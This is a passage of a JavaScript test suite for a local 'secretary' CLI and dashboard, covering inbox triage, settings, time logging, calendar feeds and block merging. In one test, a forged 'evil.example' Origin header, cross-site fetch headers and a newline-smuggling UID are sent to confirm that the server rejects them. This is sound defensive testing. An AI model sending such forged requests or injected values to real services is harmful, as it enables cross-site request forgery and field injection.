      '--body', '## 🔴 Urgent\n| Inbox | From | Subject | Summary | Action |\n|---|---|---|---|---|\n| work | Jane | Q3 | Sign-off | Drafted |\n| personal | Mom | Dinner | Sunday? | Reply |');
    run('note', 'new', '--type', 'draft', '--title', 'Re Q3', '--field', 'status=draft', '--field', 'to=jane@acme.com', '--field', 'subject=Re: Q3', '--field', 'inbox=work');
    run('note', 'new', '--type', 'followup', '--title', 'Deck for Jane', '--field', 'kind=promise', '--field', 'source=email (work): Q3 plan');
    run('note', 'new', '--type', 'followup', '--title', 'Old style', '--field', 'kind=promise', '--field', 'source=email: Lunch');
    const d = await (await fetch(`${base}/api/inbox`)).json();
    assert.deepEqual(d.inboxes.map((i) => [i.name, i.provider]), [['personal', 'connector']]);
    assert.deepEqual(d.triage.buckets[0].items.map((i) => [i.inbox, i.from, i.subject]), [['work', 'Jane', 'Q3'], ['personal', 'Mom', 'Dinner']]);
    assert.equal(d.drafts[0].inbox, 'work');
    const byTitle = Object.fromEntries(d.followups.owe.map((f) => [f.title, f]));
    assert.equal(byTitle['Deck for Jane'].inbox, 'work');
    assert.equal(byTitle['Deck for Jane'].thread, 'Q3 plan');
    assert.equal(byTitle['Old style'].inbox, undefined);
    assert.equal(byTitle['Old style'].thread, 'Lunch');
  } finally { server.close(); }
});

test('dashboard: theme settings validate and round-trip through /api/settings (#11)', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`).code, 0);
  assert.equal(run('init', '--non-interactive', '--set', 'ui_theme=neon').code, 1, 'ui_theme is validated');
  assert.equal(run('init', '--non-interactive', '--set', 'ui_mode=dusk').code, 1, 'ui_mode is validated');
  assert.equal(run('init', '--non-interactive', '--set', 'ui_theme=midnight').code, 0);
  assert.deepEqual(validateSettings({ ...defaultSettings(), ui_theme: 'deepsea', ui_mode: 'light' }), []);
  assert.ok(validateSettings({ ...defaultSettings(), ui_theme: 'Bronze' }).some((e) => /ui_theme/.test(e)));
  assert.equal(defaultSettings().ui_theme, 'bronze');
  assert.equal(defaultSettings().ui_mode, 'system');
  const getConfig = () => withHome(home, () => loadConfig());
  const server = createServer({ uiDir: home, getConfig });
  const port = await listen(server, 0);
  const base = `http://127.0.0.1:${port}`;
  const post = (body) => fetch(`${base}/api/settings`, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: JSON.stringify(body) });
  try {
    let view = await (await fetch(`${base}/api/settings`)).json();
    assert.equal(view.values.ui_theme, 'midnight');
    assert.equal(view.values.ui_mode, 'system');
    const bad = await post({ version: view.version, changes: { ui_mode: 'sepia' } });
    assert.equal(bad.status, 422);
    assert.ok((await bad.json()).errors.some((e) => /ui_mode/.test(e)));
    assert.equal((await post({ version: view.version, changes: { ui_theme: 7 } })).status, 400);
    const ok = await post({ version: view.version, changes: { ui_theme: 'aubergine', ui_mode: 'light' } });
    assert.equal(ok.status, 200, await ok.clone().text());
    const saved = await ok.json();
    assert.deepEqual(saved.changed.sort(), ['ui_mode', 'ui_theme']);
    assert.equal(saved.settings.values.ui_theme, 'aubergine');
    assert.equal((await post({ version: view.version, changes: { ui_theme: 'bronze' } })).status, 409, 'a stale version is refused');
    view = await (await fetch(`${base}/api/settings`)).json();
    assert.equal(view.values.ui_mode, 'light');
    assert.equal(getConfig().settings.ui_theme, 'aubergine');
  } finally { server.close(); }
});

test('time: kinds group blocks by title, prefix, course code or tag', async () => {
  const { kindOf } = await import('../skills/secretary/scripts/lib/timelog.mjs');
  assert.equal(kindOf('Homework 4'), 'homework');
  assert.equal(kindOf('Homework #5 (2026-11-10)'), 'homework');
  assert.equal(kindOf('Lecture 12: Entropy', 'summary'), 'lecture entropy');
  assert.equal(kindOf('Lecture 12: Entropy', 'prefix'), 'lecture');
  assert.equal(kindOf('Write report - draft 2', 'prefix'), 'write report');
  assert.equal(kindOf('PHY2048 exam review', 'code'), 'PHY2048');
  assert.equal(kindOf('EEL 3701 Lecture', 'code'), 'EEL3701');
  assert.equal(kindOf('Gym', 'code'), 'gym', 'falls back to the title');
  assert.equal(kindOf('Write #Thesis chapter', 'tag'), 'thesis');
  assert.equal(kindOf('[deep] Reading', 'tag'), 'deep');
  assert.equal(kindOf('42'), '42');
});

test('CLI time: start, finish, status, stats and estimates from the time log (#15)', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'time_min_samples=2', '--set', 'calendar_backend=connector').code, 0);
  assert.equal(run('init', '--non-interactive', '--set', 'time_group_by=week').code, 1, 'time_group_by is validated');
  assert.equal(run('init', '--non-interactive', '--set', 'time_min_samples=0').code, 1);
  assert.equal(run('config').json.settings.time_tracking, true);

  assert.equal(run('time', 'finish').code, 1, 'nothing to finish');
  let r = run('time', 'start', 'Homework 3', '--planned', '60', '--at', '-5h');
  assert.equal(r.code, 0, r.err);
  assert.equal(r.json.kind, 'homework');
  assert.match(r.json.note, /Time log \d{4}-\d{2}-\d{2}\.md$/);
  assert.equal(run('time', 'start', 'homework 3').code, 1, 'already started');
  assert.equal(run('time', 'status').json.open.length, 1);
  assert.equal(run('time', 'finish', 'Homework 3', '--at', '-3h').json.action, 'finish');
  run('time', 'start', 'Homework 4 | part 2', '--planned', '30', '--at', '-150m');
  assert.equal(run('time', 'finish', '--at', '-90m').json.summary, 'Homework 4 | part 2', 'no task: finishes the open one');
  assert.equal(run('time', 'start', 'Gym', '--at', '+2h').code, 1, '--at cannot be in the future');

  const st = run('time', 'stats').json;
  assert.equal(st.group_by, 'summary');
  const hw = st.kinds.find((k) => k.kind === 'homework part');
  assert.ok(hw, JSON.stringify(st.kinds));
  const hw3 = st.kinds.find((k) => k.kind === 'homework');
  assert.deepEqual([hw3.sessions, hw3.median_actual_min, hw3.ratio], [1, 120, 2]);

  run('time', 'start', 'Homework 5', '--planned', '40', '--at', '-80m');
  run('time', 'finish', '--at', '-1m');
  const est = run('time', 'estimate', 'Homework 9', '--duration', '45').json;
  assert.deepEqual([est.enough_data, est.basis, est.suggested_min], [true, 'ratio', 90]);
  assert.equal(run('time', 'estimate', 'Homework 9').json.suggested_min, 100, 'no plan: the typical length');
  const none = run('time', 'estimate', 'Lab report', '--duration', '50').json;
  assert.deepEqual([none.enough_data, none.basis, none.suggested_min], [false, 'default', 50]);
  const free = run('ics', 'free', '--for', 'Homework 1', '--duration', '30', '--from', 'tomorrow', '--to', '+3d', '--include-weekends');
  assert.equal(free.code, 0, free.err);
  assert.equal(free.json.duration_min, 60);
  assert.equal(free.json.estimate.kind, 'homework');

  // The log is a readable table in one note per day; a pipe in a title doesn't break it.
  const dir = path.join(home, 'V', 'Secretary', 'Time log');
  const text = fs.readdirSync(dir).map((f) => fs.readFileSync(path.join(dir, f), 'utf8')).join('\n');
  assert.equal(readNoteText(text).data.type, 'timelog');
  assert.match(text, /\| start \| Homework 4 \\\| part 2 \|/);

  assert.equal(run('init', '--non-interactive', '--set', 'time_tracking=false').code, 0);
  assert.equal(run('time', 'start', 'Homework 6').code, 1);
  assert.equal(run('time', 'estimate', 'Homework 6', '--duration', '45').json.suggested_min, 45, 'tracking off: plan unchanged');
});

test('dashboard timelog: Start/Finish for a block on today\'s calendar, same-site JSON only (#15)', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', `calendar_file=${path.join(home, 'cal.ics')}`, '--set', 'time_min_samples=1').code, 0);
  fs.writeFileSync(path.join(home, 'cal.ics'), ['BEGIN:VCALENDAR', 'VERSION:2.0',
    'BEGIN:VEVENT', 'UID:focus-1', 'DTSTART;TZID=America/New_York:20261110T140000', 'DTEND;TZID=America/New_York:20261110T153000', 'SUMMARY:Focus: thesis', 'END:VEVENT',
    'BEGIN:VEVENT', 'UID:later-1', 'DTSTART;TZID=America/New_York:20261110T170000', 'DTEND;TZID=America/New_York:20261110T180000', 'SUMMARY:Later', 'END:VEVENT',
    'BEGIN:VEVENT', 'DTSTART;TZID=America/New_York:20261110T140000', 'DTEND;TZID=America/New_York:20261110T150000', 'SUMMARY:No uid', 'END:VEVENT',
    'END:VCALENDAR', ''].join('\r\n'));
  let now = zonedToUtc(2026, 11, 10, 14, 10, 0, NY);
  const getConfig = () => withHome(home, loadConfig);
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig, clock: () => now });
  const port = await listen(server, 0);
  const base = `http://127.0.0.1:${port}/api/timelog`;
  const post = (body, headers = {}) => fetch(base, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}`, ...headers }, body: typeof body === 'string' ? body : JSON.stringify(body) });
  const start = { action: 'start', uid: 'focus-1', start: '2026-11-10T14:00' };
  try {
    // the same protections as /api/settings
    assert.equal((await post(start, { origin: 'https://evil.example' })).status, 403);
    assert.equal((await fetch(base, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(start) })).status, 403);
    assert.equal((await post(start, { 'sec-fetch-site': 'cross-site' })).status, 403);
    assert.equal((await post('action=start', { 'content-type': 'text/plain' })).status, 403);
    assert.equal((await post('{nope')).status, 400);
    assert.equal((await post({ ...start, summary: 'x'.repeat(3000) })).status, 413);
    assert.equal((await fetch(base)).status, 404);
    // strict body
    for (const body of [{ ...start, at: '2026-11-10T09:00' }, { ...start, action: 'pause' }, { ...start, start: '2pm' }, { ...start, uid: 'a\nb' }, [start], { action: 'start', start: '2026-11-10T14:00' }]) {
      assert.equal((await post(body)).status, 400, JSON.stringify(body));
    }
    assert.equal((await post({ ...start, uid: 'nope' })).status, 404);
    assert.equal((await post({ action: 'start', uid: 'later-1', start: '2026-11-10T17:00' })).status, 409, 'not on yet');
    assert.equal((await post({ ...start, action: 'finish' })).status, 409, 'not started');

    const ok = await post(start);
    assert.equal(ok.status, 200);
    const okBody = await ok.json();
    assert.deepEqual([okBody.recorded.when, okBody.recorded.summary, okBody.recorded.planned_min], ['2026-11-10T14:10', 'Focus: thesis', 90]);
    assert.equal(okBody.timelog.open[0].uid, 'focus-1');
    assert.equal((await post(start)).status, 409, 'already started');
    assert.equal((await post({ action: 'start', summary: 'No uid', start: '2026-11-10T14:00' })).status, 200, 'events without a UID go by title');

    now = zonedToUtc(2026, 11, 10, 15, 50, 0, NY); // ran over: Finish still works after the block ends
    let day = await (await fetch(`http://127.0.0.1:${port}/api/home`)).json();
    assert.equal(day.timelog.open.find((o) => o.uid === 'focus-1').elapsed_min, 100);
    const fin = await (await post({ ...start, action: 'finish' })).json();
    assert.equal(fin.timelog.done[0].actual_min, 100);
    day = await (await fetch(`http://127.0.0.1:${port}/api/home`)).json();
    assert.equal(day.timelog.enabled, true);
    assert.equal(day.timelog.done.length, 1);
    assert.equal(day.events.find((e) => e.uid === 'focus-1').typical_min, 100, 'blocks show how long they usually take');

    const text = fs.readFileSync(path.join(home, 'V', 'Secretary', 'Time log', 'Time log 2026-11-10.md'), 'utf8');
    assert.equal(text.match(/^\| 2026-11-10T/mg).length, 3);

    assert.equal(run('init', '--non-interactive', '--set', 'time_tracking=false').code, 0);
    assert.equal((await post({ action: 'finish', summary: 'No uid', start: '2026-11-10T14:00' })).status, 403);
    assert.equal((await (await fetch(`http://127.0.0.1:${port}/api/home`)).json()).timelog.enabled, false);
  } finally { server.close(); }
});

test('dashboard timelog: only today\'s blocks near midnight; an overrun block from yesterday still finishes (1.1.0 review)', async () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', `calendar_file=${path.join(home, 'cal.ics')}`).code, 0);
  fs.writeFileSync(path.join(home, 'cal.ics'), ['BEGIN:VCALENDAR', 'VERSION:2.0',
    'BEGIN:VEVENT', 'UID:late-1', 'DTSTART;TZID=America/New_York:20261110T230000', 'DTEND;TZID=America/New_York:20261110T234500', 'SUMMARY:Late reading', 'END:VEVENT',
    'BEGIN:VEVENT', 'UID:skipped-1', 'DTSTART;TZID=America/New_York:20261110T231500', 'DTEND;TZID=America/New_York:20261110T235500', 'SUMMARY:Skipped', 'END:VEVENT',
    'BEGIN:VEVENT', 'UID:early-1', 'DTSTART;TZID=America/New_York:20261111T000000', 'DTEND;TZID=America/New_York:20261111T010000', 'SUMMARY:Early', 'END:VEVENT',
    'END:VCALENDAR', ''].join('\r\n'));
  let now = zonedToUtc(2026, 11, 10, 23, 5, 0, NY);
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig: () => withHome(home, loadConfig), clock: () => now });
  const port = await listen(server, 0);
  const post = (body) => fetch(`http://127.0.0.1:${port}/api/timelog`, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: JSON.stringify(body) });
  try {
    assert.equal((await post({ action: 'start', uid: 'late-1', start: '2026-11-10T23:00' })).status, 200);
    now = zonedToUtc(2026, 11, 10, 23, 50, 0, NY); // tomorrow's 00:00 block is inside the 15-minute early window
    assert.equal((await post({ action: 'start', uid: 'early-1', start: '2026-11-11T00:00' })).status, 404, 'tomorrow\'s block is refused');
    now = zonedToUtc(2026, 11, 11, 0, 20, 0, NY); // past midnight
    assert.equal((await post({ action: 'finish', uid: 'skipped-1', start: '2026-11-10T23:15' })).status, 404, 'yesterday\'s block that was never started');
    const fin = await post({ action: 'finish', uid: 'late-1', start: '2026-11-10T23:00' });
    assert.equal(fin.status, 200, 'a block started yesterday and still open can be finished');
    assert.equal((await fin.json()).recorded.block, '2026-11-10T23:00');
  } finally { server.close(); }
});

test('calendar feeds: the dashboard reads them at most a minute old, and refresh skips the cache (#74, #77)', async () => {
  const { home, run } = sandbox();
  const prevCache = process.env.XDG_CACHE_HOME;
  process.env.XDG_CACHE_HOME = path.join(home, '.cache');
  let title = 'Old title';
  const feed = http.createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'text/calendar' });
    res.end(['BEGIN:VCALENDAR', 'VERSION:2.0', 'BEGIN:VEVENT', 'UID:feed-1', 'DTSTART;TZID=America/New_York:20261110T140000',
      'DTEND;TZID=America/New_York:20261110T150000', `SUMMARY:${title}`, 'END:VEVENT', 'END:VCALENDAR', ''].join('\r\n'));
  });
  const feedPort = await listen(feed, 0);
  const url = `http://127.0.0.1:${feedPort}/feed.ics`;
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'calendar_backend=connector', '--set', `calendar_feeds=${url}`).code, 0);
  const getConfig = () => withHome(home, loadConfig);
  const { collectEvents, refreshFeeds } = await import('../skills/secretary/scripts/lib/calendar.mjs');
  const now = zonedToUtc(2026, 11, 10, 9, 0, 0, NY);
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig, clock: () => now });
  const port = await listen(server, 0);
  const home1 = async (q = '') => (await fetch(`http://127.0.0.1:${port}/api/home?date=2026-11-10${q}`)).json();
  const titles = (d) => d.events.map((e) => e.summary);
  try {
    let d = await home1();
    assert.deepEqual(titles(d), ['Old title']);
    assert.match(d.calendar_as_of, /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}$/, 'says how old the calendar is');

    title = 'New title'; // changed in Google Calendar (or through the connector)
    assert.deepEqual(titles(await home1()), ['Old title'], 'cached copy within the minute');
    assert.deepEqual(titles(await home1('&refresh=1')), ['New title'], 'Refresh downloads it now');

    // The CLI keeps its 15-minute cache, but `ics refresh` / --refresh skip it.
    title = 'Third title';
    const s = getConfig().settings; const from = zonedToUtc(2026, 11, 10, 0, 0, 0, NY); const to = from + 86400000;
    assert.deepEqual((await collectEvents(s, from, to)).events.map((e) => e.summary), ['New title']);
    const r = await refreshFeeds(s);
    assert.equal(r.length, 1); assert.equal(r[0].ok, true); assert.ok(!r[0].feed.includes('feed.ics'), 'feed URLs stay redacted');
    assert.deepEqual((await collectEvents(s, from, to)).events.map((e) => e.summary), ['Third title']);

    // A failed download keeps the cached copy and reports it.
    feed.close(); feed.closeAllConnections?.();
    const bad = await refreshFeeds(s);
    assert.equal(bad[0].ok, false);
    assert.deepEqual((await collectEvents(s, from, to, { feedTtlMs: 0 })).events.map((e) => e.summary), ['Third title']);
    const cli = run('ics', 'refresh');
    assert.equal(cli.code, 1, 'a feed that fails makes ics refresh exit 1');
    assert.equal(cli.json.refreshed, 0); assert.equal(cli.json.feeds[0].ok, false);
    assert.equal(run('ics', 'list', '--from', '2026-11-10', '--to', '2026-11-11', '--refresh').json.events[0].summary, 'Third title', '--refresh falls back to the cached copy');
  } finally {
    server.close(); feed.close();
    if (prevCache === undefined) delete process.env.XDG_CACHE_HOME; else process.env.XDG_CACHE_HOME = prevCache;
  }
});

test('pointer file: writes from several processes at once all land (1.1.0 review)', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ptr-'));
  const file = path.join(dir, 'pointer.json');
  fs.writeFileSync(file, JSON.stringify({ vault: '/v' }), { mode: 0o600 });
  const lib = path.join(here, '..', 'skills', 'secretary', 'scripts', 'lib', 'pointer.mjs');
  // Each process bumps its own counter and a shared one, like `sec email key set` and the dashboard.
  const code = `import { updatePointer } from ${JSON.stringify(lib)};
    const me = process.argv[1];
    for (let i = 0; i < 150; i++) updatePointer(${JSON.stringify(file)}, (p) => ({ ...p, [me]: (p[me] || 0) + 1, total: (p.total || 0) + 1 }));`;
  const runOne = (name) => new Promise((resolve) => {
    const c = spawn(process.execPath, ['--input-type=module', '-e', code, name], { stdio: ['ignore', 'ignore', 'pipe'] });
    let err = ''; c.stderr.on('data', (d) => { err += d; });
    c.on('close', (status) => resolve({ status, err }));
  });
  const results = await Promise.all(['a', 'b', 'c', 'd'].map(runOne));
  for (const r of results) assert.equal(r.status, 0, r.err);
  const p = JSON.parse(fs.readFileSync(file, 'utf8'));
  assert.deepEqual([p.a, p.b, p.c, p.d, p.total, p.vault], [150, 150, 150, 150, 600, '/v'], 'no update lost');
  assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  assert.deepEqual(fs.readdirSync(dir).sort(), ['pointer.json'], 'no lock or temp file left behind');

  // A lock left by a process that died is taken over instead of blocking every later write.
  fs.writeFileSync(`${file}.lock`, '999999999');
  const { updatePointer } = await import('../skills/secretary/scripts/lib/pointer.mjs');
  assert.equal(updatePointer(file, (x) => ({ ...x, after: true })).after, true);
  assert.ok(!fs.existsSync(`${file}.lock`));
});

test('time: Finish pairs by UID after a rename, and backslashes round-trip (#40 review)', async () => {
  const { home, run } = sandbox();
  const cal = path.join(home, 'cal.ics');
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', `calendar_file=${cal}`, '--set', 'time_min_samples=2').code, 0);
  assert.equal(run('init', '--non-interactive', '--set', 'time_min_samples=21').code, 1, 'capped at the 20-session window');
  const ics = (title) => fs.writeFileSync(cal, ['BEGIN:VCALENDAR', 'VERSION:2.0',
    'BEGIN:VEVENT', 'UID:ren-1', 'DTSTART;TZID=America/New_York:20261110T140000', 'DTEND;TZID=America/New_York:20261110T150000', `SUMMARY:${title}`, 'END:VEVENT',
    'END:VCALENDAR', ''].join('\r\n'));
  ics('Essay draft');
  let now = zonedToUtc(2026, 11, 10, 14, 5, 0, NY);
  const server = createServer({ uiDir: fs.mkdtempSync(path.join(os.tmpdir(), 'sec-ui-')), getConfig: () => withHome(home, loadConfig), clock: () => now });
  const port = await listen(server, 0);
  const post = (body) => fetch(`http://127.0.0.1:${port}/api/timelog`, { method: 'POST', headers: { 'content-type': 'application/json', origin: `http://localhost:${port}` }, body: JSON.stringify(body) });
  const ev = { uid: 'ren-1', start: '2026-11-10T14:00' };
  try {
    assert.equal((await post({ action: 'start', ...ev })).status, 200);
    ics('Essay draft (renamed)');
    assert.equal((await post({ action: 'start', ...ev })).status, 409, 'still running under its new title');
    now = zonedToUtc(2026, 11, 10, 14, 50, 0, NY);
    const fin = await post({ action: 'finish', ...ev });
    assert.equal(fin.status, 200, 'a renamed event still finishes');
    assert.equal((await fin.json()).timelog.done[0].actual_min, 45);
  } finally { server.close(); }

  // A title with backslashes and pipes is stored reversibly and pairs.
  const title = 'Notes C:\\work\\x | part\\|2';
  assert.equal(run('time', 'start', title, '--planned', '30', '--at', '-2h').code, 0);
  const fin = run('time', 'finish', title, '--at', '-1h');
  assert.equal(fin.code, 0, fin.err);
  assert.equal(fin.json.summary, title);
  assert.ok(run('time', 'status').json.today.some((d) => d.summary === title && d.actual_min === 60));
});

test('time: ratio estimates need time_min_samples planned sessions', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'time_min_samples=2', '--set', 'calendar_backend=connector').code, 0);
  run('time', 'start', 'Reading 1', '--planned', '30', '--at', '-5h'); run('time', 'finish', '--at', '-4h');
  run('time', 'start', 'Reading 2', '--at', '-3h'); run('time', 'finish', '--at', '-150m');
  const est = run('time', 'estimate', 'Reading 3', '--duration', '30').json;
  assert.equal(est.enough_data, true);
  assert.equal(est.basis, 'median', 'one planned session is not enough for a ratio');
  assert.equal(est.suggested_min, 45);
});

test('CLI email: read and list respect each inbox\'s addresses when inboxes share a key (#41 review)', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-test-'));
  const srv = http.createServer((req, res) => {
    res.setHeader('content-type', 'application/json');
    if (req.url.startsWith('/emails/receiving/')) {
      const id = req.url.split('/').pop();
      if (id === 'x1') res.end(JSON.stringify({ id: 'x1', from: 'lead@y.co', to: ['sales@work.co'], subject: 'Quote', text: 'Price?' }));
      else { res.statusCode = 404; res.end(JSON.stringify({ message: 'not found' })); }
      return;
    }
    const data = Array.from({ length: 4 }, (_, i) => ({ id: `m${i}`, from: 'a@b.co', to: [i % 2 ? 'sales@work.co' : 'me@work.co'], subject: `S${i}`, created_at: `2026-12-0${i + 1}` }));
    res.end(JSON.stringify({ object: 'list', has_more: false, data }));
  });
  const port = await listen(srv, 0);
  const run = (args) => new Promise((resolve) => {
    const p = spawn(process.execPath, [SEC, ...args], { env: { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '', RESEND_API_KEY: 're_Shared_1234567890', SECRETARY_RESEND_API_URL: `http://127.0.0.1:${port}` } });
    let o = ''; let e = ''; p.stdout.on('data', (d) => { o += d; }); p.stderr.on('data', (d) => { e += d; });
    p.on('close', (code) => { let json = null; try { json = JSON.parse(o); } catch { /* not json */ } resolve({ code, out: o, err: e, json }); });
    p.stdin.end();
  });
  try {
    const sets = ['email_inboxes=work, sales', 'inbox_work_provider=resend', 'inbox_work_from=me@work.co', 'inbox_work_addresses=me@work.co',
      'inbox_sales_provider=resend', 'inbox_sales_from=sales@work.co', 'inbox_sales_addresses=sales@work.co'].flatMap((x) => ['--set', x]);
    assert.equal((await run(['init', '--non-interactive', '--vault', path.join(home, 'V'), ...sets])).code, 0);
    assert.equal((await run(['init', '--non-interactive', '--set', 'email_inboxes=default'])).code, 1, '"default" is reserved');
    const rd = await run(['email', 'read', 'x1']);
    assert.equal(rd.code, 0, rd.err);
    assert.equal(rd.json.inbox, 'sales', 'tagged by the address it was sent to, not the first inbox with the key');
    const wrong = await run(['email', 'read', 'x1', '--inbox', 'work']);
    assert.equal(wrong.code, 1);
    assert.match(wrong.err, /not sent to inbox "work"/);
    assert.equal((await run(['email', 'read', 'x1', '--inbox', 'sales'])).json.inbox, 'sales');
    const ls = await run(['email', 'list', '--limit', '3']);
    assert.equal(ls.code, 0, ls.err);
    assert.deepEqual(ls.json.emails.map((e) => [e.id, e.inbox]), [['m3', 'sales'], ['m2', 'work'], ['m1', 'sales']], 'merged list is capped at --limit');
    assert.equal(ls.json.has_more, true);
  } finally { srv.close(); }
});

// ---------- #72: merge back-to-back blocks of the same task ----------
const T = (h, m = 0) => zonedToUtc(2026, 11, 10, h, m, 0, NY);
function blocksCal(extra = []) {
  let text = 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//Test//EN\r\nEND:VCALENDAR\r\n';
  const add = (uid, summary, a, b, opts = {}) => { text = addEvent(text, { uid, summary, startMs: a, endMs: b, description: opts.description || '' }); };
  add('a1', 'Task', T(12, 25), T(15, 30), { description: 'first block notes' });
  add('a2', 'Task', T(15, 30), T(17, 30));
  add('a3', 'Task', T(17, 30), T(18, 0));
  add('b1', 'Essay', T(9), T(10));
  add('lunch', 'Lunch', T(10), T(11));
  add('b2', 'Essay', T(11), T(12)); // same task after a gap (lunch): stays separate
  add('c1', 'Other', T(18), T(19)); // touches Task but a different title
  for (const e of extra) text = e(text);
  return text;
}

test('ics: mergeableRuns joins touching blocks with the same title, keeps gaps (#72)', () => {
  const text = blocksCal();
  const day = { fromMs: T(0), toMs: zonedToUtc(2026, 11, 11, 0, 0, 0, NY), tz: NY };
  const { runs, skipped } = mergeableRuns(parseCalendar(text), day);
  assert.equal(runs.length, 1);
  assert.deepEqual([runs[0].summary, runs[0].keep, runs[0].drop, runs[0].start, runs[0].end], ['Task', 'a1', ['a2', 'a3'], T(12, 25), T(18)]);
  assert.deepEqual(skipped, []);
  const merged = parseCalendar(applyMerges(text, runs));
  const ev = merged.events.find((e) => e.uid === 'a1');
  assert.equal(ev.description, 'first block notes', 'the first block keeps its description');
  assert.ok(!merged.events.some((e) => e.uid === 'a2' || e.uid === 'a3'));
  const { events } = occurrences(merged, day.fromMs, day.toMs, NY);
  assert.deepEqual(events.filter((e) => e.summary === 'Task').map((e) => [e.start, e.end]), [[T(12, 25), T(18)]]);
  assert.equal(events.filter((e) => e.summary === 'Essay').length, 2, 'gap kept');
  // `only` limits it to the run with that event
  assert.equal(mergeableRuns(parseCalendar(text), { ...day, only: 'b1' }).runs.length, 0);
  assert.equal(mergeableRuns(parseCalendar(text), { ...day, only: 'a3' }).runs.length, 1);
});

test('ics: foreign touching blocks are skipped unless forced; recurring and all-day never merge (#72)', () => {
  const foreign = (text) => text.replace('END:VCALENDAR', ['BEGIN:VEVENT', 'UID:f1', 'DTSTART:' + new Date(T(19)).toISOString().replace(/[-:]|\.\d+/g, ''), 'DTEND:' + new Date(T(20)).toISOString().replace(/[-:]|\.\d+/g, ''), 'SUMMARY:Other', 'END:VEVENT', 'BEGIN:VEVENT', 'UID:r1', 'DTSTART;TZID=America/New_York:20261110T200000', 'DTEND;TZID=America/New_York:20261110T210000', 'RRULE:FREQ=DAILY;COUNT=2', 'SUMMARY:Other', 'END:VEVENT', 'END:VCALENDAR'].join('\r\n'));
  const text = blocksCal([foreign]);
  const day = { fromMs: T(0), toMs: zonedToUtc(2026, 11, 11, 0, 0, 0, NY), tz: NY };
  const plain = mergeableRuns(parseCalendar(text), day);
  assert.ok(!plain.runs.some((r) => r.summary === 'Other'));
  assert.deepEqual(plain.skipped.map((x) => x.uids), [['c1', 'f1']]);
  const forced = mergeableRuns(parseCalendar(text), { ...day, force: true });
  assert.deepEqual(forced.runs.find((r) => r.summary === 'Other').drop, ['f1'], 'the recurring event is never part of a run');
});

test('CLI: ics merge, and add/update merge blocks that now touch (#72)', () => {
  const { home, run } = sandbox();
  const ics = path.join(home, 'cal.ics');
  fs.writeFileSync(ics, blocksCal());
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `calendar_file=${ics}`, '--set', `timezone=${NY}`).code, 0);
  // dry run: shows the change, writes nothing, needs no yes
  let r = run('ics', 'merge', '--date', '2026-11-10', '--dry-run');
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(r.json.merges.map((m) => [m.summary, m.before, m.after]), [['Task', ['2026-11-10T12:25 → 15:30', '2026-11-10T15:30 → 17:30', '2026-11-10T17:30 → 18:00'], '2026-11-10T12:25 → 18:00']]);
  assert.ok(fs.readFileSync(ics, 'utf8').includes('UID:a2'));
  // ask (default): the merge deletes events, so it needs --confirmed
  assert.equal(run('ics', 'merge', '--date', '2026-11-10').code, 4);
  r = run('ics', 'merge', '--date', '2026-11-10', '--confirmed');
  assert.equal(r.code, 0, r.err);
  assert.ok(!fs.readFileSync(ics, 'utf8').includes('UID:a2'));
  assert.match(fs.readFileSync(path.join(home, 'V', 'Secretary', 'Log.md'), 'utf8'), /calendar_merge \| Task/);
  // nothing left: no write, no gate
  r = run('ics', 'merge', '--date', '2026-11-10');
  assert.equal(r.code, 0); assert.deepEqual(r.json.merges, []);

  // update: moving the second Essay block up against the first merges them
  r = run('ics', 'update', 'b2', '--start', '2026-11-10T10:00', '--end', '2026-11-10T11:00', '--confirmed');
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(r.json.merged.map((m) => [m.summary, m.after]), [['Essay', '2026-11-10T09:00 → 11:00']]);
  let cal = parseCalendar(fs.readFileSync(ics, 'utf8'));
  assert.equal(r.json.updated, 'b2');
  assert.ok(cal.events.some((e) => e.uid === 'b2') && !cal.events.some((e) => e.uid === 'b1'), 'the edited block survives, so `updated` names a real event');
  // add: a block that touches an existing block of the same task becomes part of it
  r = run('ics', 'add', '--summary', 'Task', '--start', '2026-11-10T18:00', '--duration', '30', '--confirmed', '--no-merge');
  assert.equal(r.code, 0, r.err); assert.equal(r.json.merged, undefined, '--no-merge');
  r = run('ics', 'add', '--summary', 'Other', '--start', '2026-11-10T17:00', '--end', '2026-11-10T18:00', '--confirmed');
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(r.json.merged.map((m) => [m.summary, m.after]), [['Other', '2026-11-10T17:00 → 19:00']]);
  cal = parseCalendar(fs.readFileSync(ics, 'utf8'));
  assert.equal(cal.events.filter((e) => e.summary === 'Other').length, 1);
